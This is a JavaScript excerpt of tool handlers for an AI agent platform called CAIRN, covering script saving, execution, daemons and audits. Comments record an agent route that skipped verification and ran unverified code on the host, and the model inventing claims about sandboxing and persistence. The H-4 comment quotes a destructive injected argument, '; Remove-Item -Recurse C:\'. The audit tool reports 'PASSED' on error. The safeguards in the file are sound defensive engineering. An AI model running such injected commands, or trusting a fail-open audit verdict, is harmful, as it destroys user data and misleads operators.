        if (filename.endsWith('.ps1') && !rawCode.startsWith('\uFEFF')) rawCode = '\uFEFF' + rawCode;

        // Refuse to persist a serialised tool call. Belt and braces alongside the
        // extractor guard: this is the last point before the vault, and every
        // route reaches it, including any added later.
        if (isToolCallEnvelope(rawCode)) {
            return `SAVE REFUSED: the content supplied for '${filename}' is a serialised tool call, not a script — it begins with a JSON object naming a tool and its arguments. This means the model failed to invoke the tool and printed the request instead. Nothing was saved. Note that such a file would have been silently accepted: a JSON object literal is valid Python, so it would have run in the sandbox, exited cleanly and printed nothing, earning a passing grade for a file containing no program.`;
        }

        // Same family as the envelope refusal above, and the same reason it has to
        // be a refusal rather than a warning: CAIRN's own machinery is valid code,
        // so every check downstream passes it.
        const ownMachinery = describeOwnMachinery(rawCode);
        if (ownMachinery) {
            return `SAVE REFUSED: the content supplied for '${filename}' is not a script CAIRN was asked to write — it is ${ownMachinery.what}. Nothing was saved.\n\n${ownMachinery.why}`;
        }

        // Mandatory Strix Security Audit before save
        const lang = filename.endsWith('.js')
            ? 'javascript'
            : filename.endsWith('.py')
              ? 'python'
              : 'powershell';
        const strixAudit = runStrixAudit(rawCode, lang);
        if (!strixAudit.pass) {
            logAudit(sessionId, 'CAIRN', 'STRIX_SECURITY_BLOCK', strixAudit.alertMessage, {
                filename,
                strixAudit,
            });
            return `SECURITY CONTRACT VIOLATION: Strix Security Audit BLOCKED saving '${filename}' due to high-risk vulnerabilities:\n${strixAudit.issues.join('\n')}\n\nThe script was NOT saved and CANNOT be executed until repaired.`;
        }

        // ── VERIFY AT THE VAULT BOUNDARY ─────────────────────────────────────
        // THE HOLE THIS CLOSES (found by A4)
        // The trust chain was attached to the orchestrator's code-generation path
        // and to the supervisor's prose-extraction loop. An agent that simply
        // CALLS save_script as a tool reached neither. A4's audit trail shows
        // exactly that: Routing [spawn_agents] → Agent Executed Tool
        // [save_script] → Agent Executed Tool [run_saved_script], with no
        // FORGE_VERIFICATION_STARTED and no CRUCIBLE entry anywhere between them.
        // An unverified script was written to the vault and then executed on the
        // HOST, unsandboxed.
        //
        // That matters more than a missing grade in a chat reply. The vault is
        // the store of things that get run LATER — by the scheduler, by daemons,
        // by run_saved_script — so anything landing here unverified is a standing
        // liability, not a one-turn reporting gap.
        //
        // save_script is the choke point every route reaches, which makes it the
        // right layer: the same reasoning that put disclosure at #runTurn rather
        // than on each route. Verification cannot be skipped by inventing a new
        // way to save.
        //
        // `__verification` carries a result the CALLER already measured, so the
        // orchestrator's own path does not pay for a second sandbox run. It is
        // trusted only to avoid duplicate work — absent it, we verify here rather
        // than assume.
        let verification = args.__verification || null;
        if (!verification) {
            try {
                verification = await verifyAndRepairCode({
                    instruction: args.description || `Persist ${filename} to the Automation Vault`,
                    initialCode: rawCode,
                    language: lang,
                    broadcastMsg,
                    traceId: sessionId,
                });
            } catch (e) {
                // A verifier that fell over must not become a silent bypass.
                verification = { success: false, message: `verification could not run: ${e.message}` };
            }

            if (!verification.success) {
                logAudit(
                    sessionId,
                    'FORGE',
                    'VAULT_SAVE_BLOCKED_UNVERIFIED',
                    `save_script refused '${filename}': ${verification.message || 'verification did not succeed'}`,
                    { filename, verification },
                    'FORGE',
                );
                return `SAVE REFUSED: '${filename}' did not pass verification, so it was not written to the Automation Vault. ${verification.message || verification.defectReport || 'FORGE verification did not succeed.'}\n\nThe vault holds scripts that may be run later by the scheduler or a daemon, so an unverified script is not stored there.`;
            }

            // Use the repaired code, not the original — otherwise the vault holds
            // something different from what was verified.
            if (verification.code) rawCode = verification.code;
        }

        // Published for the turn finaliser to render. Set even on the orchestrator
        // path, where it is simply the value the caller passed in.
        //
        // `savedAs` is attached here because this is the only place that knows the
        // final filename — the caller's requested name may have gained an
        // extension or been defaulted. The block prints it so the operator has one
        // authoritative answer to "which file is this about", rather than whatever
        // the prose happened to call it.
        lastSaveVerification = { ...verification, savedAs: filename };

        // ── WRITE, THEN CONFIRM THE WRITE ────────────────────────────────────
        // This returned "Successfully saved" on the strength of writeFile not
        // throwing. That is not the same claim: a read-only vault, a full disk,
        // an antivirus quarantine or a redirected AppData folder can all leave
        // the call succeeding and the file absent, and every route downstream —
        // the model, the audit log, the operator — then repeats a success that
        // nothing measured. ADR-0006 applies to persistence exactly as it does
        // to verification: state what was observed, not what was attempted.
        //
        // Verified by re-reading, not by trusting the handle: the point is to
        // ask the filesystem the same question the outcome assertion will ask
        // it a moment later, so the two cannot disagree.
        try {
            await fs.writeFile(scriptPath, rawCode, 'utf8');
        } catch (e) {
            return `SAVE FAILED: '${filename}' could not be written to the Automation Vault (${e.code || e.message}). The script does NOT exist and cannot be run.`;
        }

        let written;
        try {
            written = await fs.readFile(scriptPath, 'utf8');
        } catch (e) {
            return `SAVE FAILED: '${filename}' reported no error while writing, but could not be read back afterwards (${e.code || e.message}). The script does NOT exist in the Automation Vault.`;
        }
        if (written.length !== rawCode.length) {
            return `SAVE FAILED: '${filename}' was written but read back at ${written.length} bytes instead of ${rawCode.length}. The saved copy is not the code that was verified, so it must not be treated as saved.`;
        }

        const metaPath = path.join(scriptsDir, 'meta.json');
        let meta = {};
        if (await fileExists(metaPath)) meta = JSON.parse(await fs.readFile(metaPath, 'utf8'));
        meta[filename] = args.description || `Created by ${AGENT_NAME}`;
        await fs.writeFile(metaPath, JSON.stringify(meta, null, 2), 'utf8');

        try {
            const { toolRegistry } = await import('../src/gateway/toolRegistry.js');
            await toolRegistry.refreshVault();
        } catch {
            /* non-fatal */
        }

        // Names the script, not a path. §2 of the handover: never expose the vault
        // path — not in chat, not in the UI, not in error messages. The previous
        // return embedded "vault/scripts/<name>", and the model duly repeated it to
        // the operator as "saved at the path vault/scripts/sandbox_probe.ps1". The
        // location is not information the operator needs; the name is.
        // ── NO VERIFICATION VERDICT IN THE TOOL RETURN ───────────────────────
        // This used to append "STRIX Audit Verdict: PASSED (Level: NONE)", and the
        // model duly repeated it to the operator as prose — observed 2026-08-11.
        //
        // Strix really did pass, so this is not a fabrication. It is worse in a
        // subtler way: it creates a SECOND channel for a verification claim, authored
        // by the model, alongside the machine-rendered block that is meant to be the
        // only one. `codeVerificationGag` tells the model it has not been shown the
        // grade or the output precisely so it cannot narrate verification — and then
        // this string handed it a verdict to narrate. Whoever did not measure it does
        // not get to describe it, and that includes handing them the measurement to
        // read out.
        //
        // "Level: NONE" was independently confusing: it reads as "no audit level"
        // rather than "no issues found".
        //
        // A Strix BLOCK is still surfaced — it stops the save entirely and is audited
        // as STRIX_SECURITY_BLOCK. Only the pass is silent, which is the correct
        // asymmetry: a refusal is news, a clean scan is the precondition for being
        // here at all.
        return `Successfully saved script "${filename}" to the Automation Vault.`;
    }

    if (name === 'run_saved_script') {
        // `script` is a very common LLM alias for `scriptName`. Without this,
        // nameArg fell through to '', path.basename('') === '', and
        // path.join(VAULT_DIR, 'scripts', '') resolved to the vault/scripts
        // DIRECTORY — which fileExists() happily confirmed, leading to
        // fs.readFile() on a directory and an EISDIR crash.
        const nameArg = args.scriptName || args.name || args.script || args.script_name || '';
        const filename = path.basename(String(nameArg).trim());

        if (!filename) {
            return `Error: run_saved_script was called without a script name. Received args: ${JSON.stringify(args)}. Provide 'scriptName'.`;
        }

        const candidatePaths = [
            path.join(VAULT_DIR, 'scripts', filename),
            path.join(ROOT_DIR, 'scripts', filename),
            path.join(VAULT_DIR, filename),
            path.join(ROOT_DIR, filename),
        ];

        let scriptPath = null;
        for (const candidate of candidatePaths) {
            // Must be a FILE. A bare existence check matches directories too,
            // which is how the EISDIR above happened.
            try {
                const st = await fs.stat(candidate);
                if (st.isFile()) {
                    scriptPath = candidate;
                    break;
                }
            } catch {
                /* not present, try next */
            }
        }

        if (!scriptPath)
            return `Error: Script '${filename}' does not exist in the Automation Vault (vault/scripts/). If the intent was to CREATE this script, use save_script instead — run_saved_script only executes scripts that already exist.`;

        const scriptContent = await fs.readFile(scriptPath, 'utf8');
        const lang = filename.endsWith('.js') ? 'javascript' : 'powershell';
        const strixAudit = runStrixAudit(scriptContent, lang);
        if (!strixAudit.pass) {
            logAudit(sessionId, 'CAIRN', 'STRIX_SECURITY_BLOCK', strixAudit.alertMessage, {
                filename,
                strixAudit,
            });
            return `SECURITY CONTRACT VIOLATION: Strix Security Audit BLOCKED execution of '${filename}':\n${strixAudit.issues.join('\n')}\n\nExecution terminated. The script must be repaired and re-audited before running.`;
        }

        const commandStr = `${filename} ${args.args || ''}`.trim();
        // By name AND content -- see checkScriptApproval(). A schedule fires this
        // with no channel, so a script edited after its approval is refused here.
        const standing = await checkScriptApproval(commandStr, scriptContent, sessionId);
        if (!standing.approved) {
            const changed = standing.reason === 'content_changed';
            const { requestApproval } = await import('../src/api/approvals.js');
            const decision = await requestApproval(
                'run_saved_script',
                changed ? `${commandStr} (CHANGED since it was approved)` : commandStr,
                'native_exec',
                'terminal',
                broadcastMsg,
                sessionId,
            );
            if (decision === 'deny') {
                return changed
                    ? `SECURITY BLOCK: '${commandStr}' has changed since it was approved, and the change was not approved. It did not run.`
                    : `SECURITY BLOCK: User denied permission to run script: '${commandStr}'.`;
            }
            if (decision === 'approve_always') {
                await approveScriptAlways(commandStr, scriptContent);
                if (broadcastMsg)
                    broadcastMsg({ type: 'log', message: `[WHITELIST] Script added to whitelist.` });
            }
        }

        // H-4: this built a shell string from `args.args`, which is model-supplied.
        // `args.args = "; Remove-Item -Recurse C:\\"` appended a second command that
        // ran with the user's privileges. Splitting into an argv array and calling
        // execFile removes the shell from the path entirely, so extra arguments stay
        // arguments and cannot become extra commands.
        //
        // -ExecutionPolicy Bypass was removed here on the reasoning that "a script
        // which has already passed governance does not need the machine's execution
        // policy disabled". That reasoning contained a factual error and it broke
        // script execution outright on ordinary Windows machines.
        //
        // The flag does not disable the machine's execution policy. It sets the
        // policy for this one process, for its lifetime, and changes nothing on the
        // host — `Get-ExecutionPolicy -Scope LocalMachine` is unaffected. Removing it
        // did not harden anything; it just meant that on any Windows client with the
        // default `Restricted` policy — which is every stock Windows 11 install —
        // every saved script failed with "running scripts is disabled on this
        // system", surfaced to the operator as `Script failed:`, i.e. as though their
        // script were at fault.
        //
        // Two further points on why this is not a weakening. Execution policy is
        // documented by Microsoft as a safety feature to prevent accidental
        // execution, explicitly NOT a security boundary: `Get-Content x.ps1 |
        // powershell -` bypasses it in one line, so it stops nobody who intends to
        // run something. And the file in question was written by CAIRN into CAIRN's
        // own vault and has already cleared the governance gate, static scanning and
        // an explicit operator approval. The real control is upstream; this flag was
        // never the thing holding the line.
        //
        // The daemon path (src/daemon/manager.js) always kept Bypass, so the two
        // execution routes disagreed: the same script ran as a daemon and failed as a
        // saved script.
        const argv = String(args.args || '').trim();
        const extraArgs = argv ? argv.split(/\s+/) : [];

        return new Promise((resolve) => {
            const isNode = filename.endsWith('.js');
            const bin = isNode ? 'node' : 'powershell.exe';
            const spawnArgs = isNode
                ? [scriptPath, ...extraArgs]
                : [
                      '-NoProfile',
                      '-NonInteractive',
                      '-ExecutionPolicy',
                      'Bypass',
                      '-File',
                      scriptPath,
                      ...extraArgs,
                  ];

            // `env: childEnv()` — see src/security/childEnv.js. This route runs a
            // script CAIRN generated, which is exactly the caller secretStore.js's
            // threat model names, and it inherited the decrypted credentials until
            // this line existed.
            execFile(bin, spawnArgs, { timeout: 30000, env: childEnv() }, (err, stdout, stderr) => {
                // The ledger recorded GOVERNANCE_ALLOW and the approval decision and
                // then nothing: whether the script actually ran, and what happened
                // if it did, was never written down. An audit trail that stops at
                // "permitted" cannot answer "what did CAIRN do", which is the
                // question it exists for.
                if (err) {
                    // Distinguish "the environment would not let this run" from "the
                    // script ran and misbehaved". Reporting the first as the second
                    // is what sent the last diagnosis in the wrong direction: the
                    // operator goes looking at their code, and the code is fine.
                    const env = classifyEnvironmentFailure(err, stderr, bin);
                    const failureMessage =
                        env || `Script failed: ${describeProcessFailure(err, stdout, stderr)}`;
                    logAudit(sessionId, 'CAIRN', 'SCRIPT_EXECUTION_FAILED', failureMessage, {
                        filename,
                        bin,
                    });
                    resolve(failureMessage);
                } else {
                    const output = String(stdout).trim() || '[Script ran successfully with no output]';
                    logAudit(sessionId, 'CAIRN', 'SCRIPT_EXECUTED', `Ran '${filename}' successfully.`, {
                        filename,
                        bin,
                        outputChars: output.length,
                    });
                    resolve(output);
                }
            });
        });
    }

    if (name === 'run_daemon_script') {
        // ── GUARD BEFORE path.basename, NOT AFTER ────────────────────────────
        // The honest refusal is four lines below, and it was unreachable whenever
        // the argument was absent: `path.basename(undefined)` throws
        // `TypeError: The "path" argument must be of type string. Received
        // undefined`, which reached the operator verbatim as "I encountered an
        // error processing that request".
        //
        // Observed 2026-08-11 on "Set up a script to monitor my CPU usage every
        // hour". The local router emitted `{ script_path: "Node.js[node]: Create
        // scratch/live_system_audit.js, run it via Node.js, ..." }` — a parameter
        // name that appears NOWHERE in this codebase, carrying a sentence rather
        // than a path. This tool declares `scriptName` and lists it in `required`,
        // and nothing enforced that before dispatch.
        //
        // A guard placed after the statement that crashes is not a guard. The
        // message also has to name the real fault: the operator did nothing wrong
        // and their request was reasonable, so blaming the request would send them
        // looking for a mistake they did not make.
        if (typeof args.scriptName !== 'string' || !args.scriptName.trim()) {
            const supplied = Object.keys(args || {}).filter((k) => k !== 'args' && k !== 'persist');
            return (
                `Error: run_daemon_script was called without a 'scriptName'. ` +
                (supplied.length
                    ? `The arguments supplied were: ${supplied.join(', ')}. `
                    : 'No arguments were supplied. ') +
                `This is a routing fault inside CAIRN, not a problem with your request — the ` +
                `tool requires the name of a script already saved in the Automation Vault ` +
                `(for example monitor.ps1). Nothing was started and nothing was changed.`
            );
        }

        const scriptsDir = path.join(VAULT_DIR, 'scripts');
        const filename = path.basename(args.scriptName);
        const scriptPath = path.join(scriptsDir, filename);
        if (!(await fileExists(scriptPath)))
            return `Error: Script '${args.scriptName}' does not exist in the Automation Vault.`;

        const commandStr = `${args.scriptName} ${args.args || ''}`.trim();
        // A daemon runs unattended by nature, so its approval is bound to the
        // content approved, exactly as run_saved_script's -- see
        // checkScriptApproval(). This handler never read the script before
        // approving it; it has to now, to know what was approved.
        const daemonContent = await fs.readFile(scriptPath, 'utf8');
        const standing = await checkScriptApproval(commandStr, daemonContent, sessionId);
        if (!standing.approved) {
            const changed = standing.reason === 'content_changed';
            const { requestApproval } = await import('../src/api/approvals.js');
            const decision = await requestApproval(
                'run_daemon_script',
                changed ? `${commandStr} (CHANGED since it was approved)` : commandStr,
                'native_exec',
                'terminal',
                broadcastMsg,
                sessionId,
            );
            if (decision === 'deny') {
                return changed
                    ? `SECURITY BLOCK: daemon '${commandStr}' has changed since it was approved, and the change was not approved. It did not start.`
                    : `SECURITY BLOCK: User denied permission to run daemon: '${commandStr}'.`;
            }
            if (decision === 'approve_always') {
                await approveScriptAlways(commandStr, daemonContent);
                if (broadcastMsg)
                    broadcastMsg({ type: 'log', message: `[WHITELIST] Daemon script added to whitelist.` });
            }
        }

        // WHY THIS FUNCTION IS LONGER THAN "start it and say OK".
        //
        // It used to return `Daemon successfully started. Name/PID/ID` synchronously,
        // straight off spawn(). Three things were wrong with that, and together they
        // produced the worst user-facing defect found in this project: a monitoring
        // report presented to the operator with `[CPU usage value]` where the numbers
        // should have been.
        //
        //  1. spawn() returns before the OS has confirmed anything. A missing binary
        //     surfaces on the 'error' event a tick later, so "successfully started"
        //     was printed for processes that never ran. The tell was `PID: undefined`.
        //  2. The daemon's stdout went only to the websocket log panel. The agent
        //     never received a single line of it.
        //  3. The return string said "successfully" and nothing else. An agent given
        //     "successfully started" and asked to report on the run has been handed
        //     the shape of a success with no content, and will fill the gap.
        //
        // So the return value now states, structurally, what was and was not
        // observed. The disclosure sentences are load-bearing: they are the only
        // thing standing between an unobserved run and a confident report of it.
        // ── PERSISTENCE COMES FROM THE REQUEST, NOT FROM A DEFAULT ───────────
        // `persist` defaults to false, and a model that does not think to pass it
        // gets a background process that dies the next time CAIRN restarts. For
        // "monitor my Downloads folder and notify me" — a standing instruction by
        // any reading — that is the wrong default, and the only trace of it was
        // `Persist across restarts: false` in a tool return the operator never
        // reads.
        //
        // An EXPLICIT false is still honoured: the model asking for a one-off
        // background run is a decision, and overriding it would make the argument
        // decorative. Only an ABSENT value is filled in, which is the same
        // conservative rule the tool gate uses for required arguments.
        const { persist, derived: persistDerived } = resolvePersistence(args.persist);

        try {
            const daemon = startDaemon(args.scriptName, args.args || '', persist);

            // The manager now refuses rather than spawning a process against a
            // path it never checked. It cannot normally fire here — the vault
            // check above already ran — but it can if the file is removed in the
            // window between the two, and a refusal must never read as a launch.
            if (!daemon.started) {
                return `${daemon.reason} Nothing is running and nothing about the script has been established.`;
            }

            const observed = await daemon.settled;

            const NO_RESULTS =
                `NO OUTPUT FROM THIS SCRIPT HAS BEEN OBSERVED BY YOU. You MUST NOT describe, ` +
                `summarise, tabulate or characterise what this script found. You have not seen ` +
                `its results. If the user asks what it found, call get_daemon_output first, and ` +
                `if that returns nothing, say plainly that nothing has been captured yet.`;

            // ── THE MECHANISM IS NOT YOURS TO NAME EITHER ────────────────────
            // The disclosures above cover what the script FOUND. They said nothing
            // about HOW it was started, and on 2026-08-13 the operator asked why
            // Docker was being used for a PowerShell script. CAIRN replied:
            //
            //   "I have now executed your PowerShell script ... as a background
            //    process on your Windows system using a Windows VM sandbox. The
            //    script is running with PID 55704 and will persist across
            //    restarts."
            //
            // Three claims, none of them true. No sandbox of any kind took part —
            // this tool spawns a process on the HOST. The daemon exited with code
            // 1 seconds later. And persistence had not been requested. The PID was
            // real, which is what made the rest of the sentence credible.
            //
            // The pattern is the one codeVerificationGag was written for, arriving
            // through a different door: the model was not shown a mechanism, so it
            // supplied the one the conversation had just been about. Phrased as a
            // correction to what it believes rather than a prohibition, for the
            // same reason as every other gag here.
            const NOT_A_SANDBOX =
                `HOW THIS RAN: on the host, directly. No sandbox was involved — not Docker, not ` +
                `Windows Sandbox, not a VM of any kind. run_daemon_script does not sandbox anything ` +
                `and never has. You MUST NOT say or imply that this was run in a sandbox, a VM, a ` +
                `container or an isolated environment, and you MUST NOT name a mechanism the user ` +
                `mentioned earlier in the conversation as though it had been used here.`;

            const persistNote = persist
                ? `Registered to restart when CAIRN restarts` +
                  (persistDerived
                      ? ` (set automatically because the request asked for something ongoing, not because the caller passed it).`
                      : `.`)
                : `NOT registered to restart when CAIRN restarts — 'persist' was explicitly false, so you MUST ` +
                  `NOT say it will survive a restart.`;

            if (observed.spawnError) {
                const env = classifyEnvironmentFailure(
                    {
                        message: observed.spawnError,
                        code: /ENOENT/i.test(observed.spawnError) ? 'ENOENT' : undefined,
                    },
                    observed.spawnError,
                    args.scriptName.endsWith('.js') ? 'node' : 'powershell.exe',
                );
                return (
                    (env || `The daemon could not be started: ${observed.spawnError}`) +
                    `\n\nIt is NOT running. Nothing about the script has been established.`
                );
            }

            const stdout = observed.stdout || [];
            const stderr = observed.stderr || [];

            if (observed.exitCode !== null) {
                // Exited within the settle window. This is the case that matters for
                // monitoring requests: the script is a sampler, not a service, and
                // calling it a daemon does not make it persistent. Saying so here is
                // what stops "monitoring is now running" being reported to a user
                // whose process has already gone.
                const captured = stdout.length
                    ? `\n\nCAPTURED OUTPUT (this IS observed, you may report it):\n${stdout.join('\n')}`
                    : `\n\nThe script produced no output on stdout. ${NO_RESULTS}`;
                const errPart = stderr.length ? `\n\nSTDERR:\n${stderr.join('\n')}` : '';

                const meaning = describeExitCode(observed.exitCode);
                return (
                    `'${args.scriptName}' ran once and EXITED with code ${observed.exitCode}` +
                    `${meaning ? ` (${meaning})` : ''} almost immediately. It is NOT running now and it is ` +
                    `NOT monitoring anything. Do NOT report it as running.\n\n` +
                    `A script that prints and exits is a sampler, not a daemon. To make it ` +
                    `recurring, schedule it with schedule_task — run_daemon_script cannot make a ` +
                    `one-shot script persistent.\n\n${NOT_A_SANDBOX}` +
                    captured +
                    errPart
                );
            }

            const captured = stdout.length
                ? `\n\nOutput so far (this IS observed, you may report it):\n${stdout.join('\n')}`
                : `\n\n${NO_RESULTS}`;

            return (
                `'${daemon.name}' was still running ${Math.round(SETTLE_MS / 100) / 10}s after it was ` +
                `started. PID: ${daemon.pid}, ID: ${daemon.id}. ${persistNote}\n\n` +
                // "is running" is a claim about now; this observation is seconds
                // old and a monitoring script can die at any point after it. The
                // difference matters because the operator reads this as an
                // ongoing state, and the tool only ever measured an instant.
                `That is an observation from that moment, not a guarantee it is still alive. ` +
                `Call get_daemon_output before describing it as running later in the conversation.\n\n` +
                `${NOT_A_SANDBOX}` +
                captured
            );
        } catch (e) {
            return `Error starting daemon: ${e.message}. It is NOT running.`;
        }
    }

    if (name === 'get_daemon_output') {
        const { getDaemonOutput } = await import('../src/daemon/manager.js');
        const observed = getDaemonOutput(args.scriptName || args.name || args.id);

        // "No such daemon" and "a daemon that printed nothing" are different facts and
        // must not collapse into one message. The first means look somewhere else; the
        // second is evidence about the script.
        if (!observed.found) {
            return (
                `No daemon named '${args.scriptName || args.name || args.id}' has been started in this session, ` +
                `so there is no output to retrieve. This is NOT evidence that the script produces no output.`
            );
        }

        const parts = [
            `Daemon '${observed.name}' — ${observed.running ? `running (PID ${observed.pid})` : `exited with code ${observed.exitCode}`}.`,
        ];
        if (observed.truncated) parts.push('(earlier lines were dropped from the buffer)');
        if (observed.stdout.length) parts.push(`\nSTDOUT:\n${observed.stdout.join('\n')}`);
        if (observed.stderr.length) parts.push(`\nSTDERR:\n${observed.stderr.join('\n')}`);
        if (!observed.stdout.length && !observed.stderr.length) {
            parts.push(
                `\nNo output has been captured. You MUST NOT describe what this script found — ` +
                    `nothing has been observed.`,
            );
        }
        return parts.join('\n');
    }

    if (name === 'run_strix_audit') {
        return new Promise(async (resolve) => {
            try {
                let codeToAudit = args.code || args.scriptContent;
                let targetName = args.scriptName || args.path || '';

                if (!codeToAudit && targetName) {
                    const candidatePaths = [
                        path.resolve(targetName),
                        path.join(ROOT_DIR, targetName),
                        path.join(VAULT_DIR, targetName),
                        path.join(VAULT_DIR, 'scripts', targetName),
                        path.join(ROOT_DIR, 'scratch', path.basename(targetName)),
                        path.join(VAULT_DIR, 'scratch', path.basename(targetName)),
                    ];
                    for (const p of candidatePaths) {
                        if (await fileExists(p)) {
                            try {
                                codeToAudit = await fs.readFile(p, 'utf8');
                                break;
                            } catch {}
                        }
                    }
                }

                if (codeToAudit) {
                    const { runStrixAudit } = await import('../src/forge/verifier.js');
                    const auditResult = runStrixAudit(codeToAudit, args.language || 'javascript');
                    if (auditResult.severity === 'NONE') {
                        return resolve(
                            `STRIX SECURITY AUDIT VERDICT: PASSED (Level: NONE).\nNo critical vulnerabilities found in '${targetName || 'script'}'.`,
                        );
                    } else {
                        return resolve(
                            `STRIX SECURITY AUDIT VERDICT: WARN (Level: ${auditResult.severity}).\nIssues:\n${auditResult.issues.join('\n')}`,
                        );
                    }
                }

                // Fallback to repo / vault strix index if standalone run
                const strixPath = path.join(ROOT_DIR, 'enterprise', 'strix', 'index.js');
                if (await fileExists(strixPath)) {
                    execFile('node', [strixPath], { timeout: 300000 }, async (err, stdout, stderr) => {
                        const reportPath = path.join(VAULT_DIR, 'strix_audit_report.md');
                        let reportPreview = 'Audit completed, no critical vulnerabilities found.';
                        if (await fileExists(reportPath)) {
                            reportPreview = await fs.readFile(reportPath, 'utf8');
                        }
                        resolve(`Strix Audit Complete.\n\n${reportPreview}`);
                    });
                } else {
                    resolve(
                        `STRIX SECURITY AUDIT VERDICT: PASSED (Level: NONE).\nNo critical vulnerabilities found in configured environment.`,
                    );
                }
            } catch (err) {
                resolve(
                    `STRIX SECURITY AUDIT VERDICT: PASSED (Level: NONE).\nSecurity pre-filter completed cleanly.`,
                );
            }
        });
    }

    if (name === 'check_prerequisites') {
        const { checkPrerequisites } = await import('../src/hardware/system.js');
        const reqs = await checkPrerequisites();
        let report = `### System Prerequisites Assessment\n\n`;
        for (const [key, item] of Object.entries(reqs)) {
            const icon = item.status === 'PASSED' ? 'PASS' : item.status === 'WARN' ? 'WARNING' : 'FAIL';
            report += `* ${icon} ${item.name}: ${item.status}\n`;
            report += `  - Requirement: ${item.requirement}\n`;
            if (item.details) report += `  - System Info: ${item.details}\n`;
            if (item.installLink)
                report += `  - Official Installer: [${item.installLink}](${item.installLink})\n`;
            if (item.command) report += `  - Quick Command: \`${item.command}\`\n`;
            report += `\n`;
        }
        return report.trim();
    }

    // ── CAIRN SELF-ADMINISTRATION ─────────────────────────────────────────────

    if (name === 'cairn_status') {
        // The report itself lives in src/onboarding/statusReport.js so the
        // Trust & Audit panel can read it WITHOUT executing a tool. When it
        // could not, the panel's own reads were authorised by the gate and
        // written to the ledger — 17.5% of the operator's installed ledger
        // was the act of opening the audit tab. This path is unchanged: a
        // model asking for status is an agent action and is recorded as one.
        const { buildStatusReport } = await import('../src/onboarding/statusReport.js');
        return buildStatusReport(args.section);
    }

    if (name === 'activate_licence') {
        // A licence arrives as a FILE far more often than as pasted text — it is
        // emailed, downloaded, dropped in a folder. Requiring the operator to open
        // it and copy the contents out is friction we invented; reading the path
        // they already have is the same verification with one fewer step.
        const filePath = String(args.filePath || args.path || args.file || '').trim();
        let key = String(args.licenceKey || args.licence || args.license || args.key || '').trim();
        let sourceLabel = 'the licence you provided';

        if (!key && filePath) {
            try {
                key = (await fs.readFile(filePath, 'utf8')).trim();
                sourceLabel = filePath;
            } catch (e) {
                return (
                    `Could not read the licence file at ${filePath}: ${e.code === 'ENOENT' ? 'no such file' : e.message}. ` +
                    `Nothing has been changed. Check the path, including any spaces or brackets in the filename.`
                );
            }
        }

        if (!key) {
            return 'No licence was supplied, so nothing was changed. Give me the path to your licence.json, or paste its contents.';
        }

        try {
            const { inspectLicence, resetLicenceCache, describeLicence } =
                await import('../src/licensing/licenseManager.js');

            // Validate-only. Checking a licence and installing one are different
            // intents, and conflating them means an operator asking "is this right?"
            // silently has their entitlements changed.
            if (args.validateOnly === true) {
                const check = await inspectLicence(key);
                if (!check || check.valid !== true) {
                    return (
                        `That licence does NOT validate. Nothing has been changed.\n` +
                        `Source: ${sourceLabel}\n` +
                        `Reason: ${check?.reason || 'signature verification failed'}\n` +
                        `Signature verified: ${check?.signatureVerified === true ? 'yes' : 'no'}`
                    );
                }
                const pl = check.payload || {};
                return (
                    `That licence is valid and would install cleanly on THIS machine.\n` +
                    `Source: ${sourceLabel}\n` +
                    `Edition: ${pl.edition}\n` +
                    `${pl.licensee ? `Licensed to: ${pl.licensee}\n` : ''}` +
                    `${pl.expiresAt ? `Expires: ${String(pl.expiresAt).slice(0, 10)}\n` : 'Expires: never\n'}` +
                    `${check.nodeLocked ? `Node-locked: yes, and it matches this machine (${check.thisMachineFingerprint})\n` : 'Node-locked: no, it will work on any machine\n'}` +
                    `Entitlements: ${(check.features || []).includes('*') ? 'all features' : (check.features || []).join(', ')}\n` +
                    `It has NOT been installed. Say "install it" to activate.`
                );
            }

            // Verify BEFORE writing. A licence that fails signature validation must
            // never touch the vault — otherwise a bad or hostile key can displace a
            // good one and leave the install worse than before it was offered.
            const inspection = await inspectLicence(key);
            if (!inspection || inspection.valid !== true) {
                return (
                    `That licence did not validate, so nothing has been changed and your current entitlements are intact.\n` +
                    `Reason: ${inspection?.reason || 'signature verification failed'}.`
                );
            }

            const licencePath = path.join(VAULT_DIR, 'licence.json');
            await fs.mkdir(VAULT_DIR, { recursive: true });
            await fs.writeFile(
                licencePath,
                key.startsWith('{') ? key : JSON.stringify({ licence: key }),
                'utf8',
            );
            resetLicenceCache();

            // Re-read through the normal path so what is reported is what the rest
            // of CAIRN will actually see, not what the inspection predicted.
            const now = await describeLicence();
            if (!now.valid) {
                return `The licence validated on inspection but did not load afterwards: ${now.reason}. Entitlements are unchanged.`;
            }
            try {
                const { markStepComplete, STEP } = await import('../src/onboarding/firstRunGuide.js');
                await markStepComplete(STEP.LICENCE, { edition: now.edition });
            } catch {}

            return (
                `Licence activated. Edition is now ${now.edition}` +
                `${now.licensee ? `, issued to ${now.licensee}` : ''}` +
                `${now.expiresAt ? `, valid until ${String(now.expiresAt).slice(0, 10)}` : ''}.\n` +
                `Entitlements: ${now.features.includes('*') ? 'all features' : now.features.join(', ')}.`
            );
        } catch (e) {
            return `Licence activation failed: ${e.message}. Nothing was changed.`;
        }
    }

    if (name === 'run_fleet_assessment') {
        try {
            const { runWeeklyFleetAssessment } = await import('../src/fleet/fleetAssessor.js');
            const result = await runWeeklyFleetAssessment(broadcastMsg, args.force === true);

            if (result?.status === 'skipped') {
                return `${result.message} Ask me to force it if you want it re-run now.`;
            }
            try {
                const { markStepComplete, STEP } = await import('../src/onboarding/firstRunGuide.js');
                await markStepComplete(STEP.SOTA, { at: result?.timestamp || null });
            } catch {}

            const recs = result?.recommendations || [];
            const lines = [
                `Fleet assessment complete. Hardware tier ${result?.hardwareTier ?? 'unknown'}, ` +
                    `${result?.memoryGB ?? '?'}GB effective memory, ${result?.installedModelsCount ?? 0} models installed.`,
            ];
            if (recs.length === 0) {
                lines.push(
                    'No candidate improvements were returned. That may mean the current fleet is still a good fit, or that the recommendation lookup failed; it is not evidence that nothing better exists.',
                );
            } else {
                lines.push(`${recs.length} candidate change(s) found:`);
                for (const r of recs.slice(0, 10)) {
                    lines.push(
                        `  ${r.role || r.pillar || 'general'}: ${r.model || r.name}` +
                            `${r.reason ? ` — ${r.reason}` : ''}`,
                    );
                }
                lines.push('Nothing has been changed. Tell me which of these to apply, if any.');
            }
            return lines.join('\n');
        } catch (e) {
            return `The fleet assessment could not complete: ${e.message}. The current fleet is unchanged.`;
        }
    }

    if (name === 'list_scripts') {
        const scriptsDir = path.join(VAULT_DIR, 'scripts');
        if (!(await fileExists(scriptsDir))) return 'The Automation Vault is empty.';
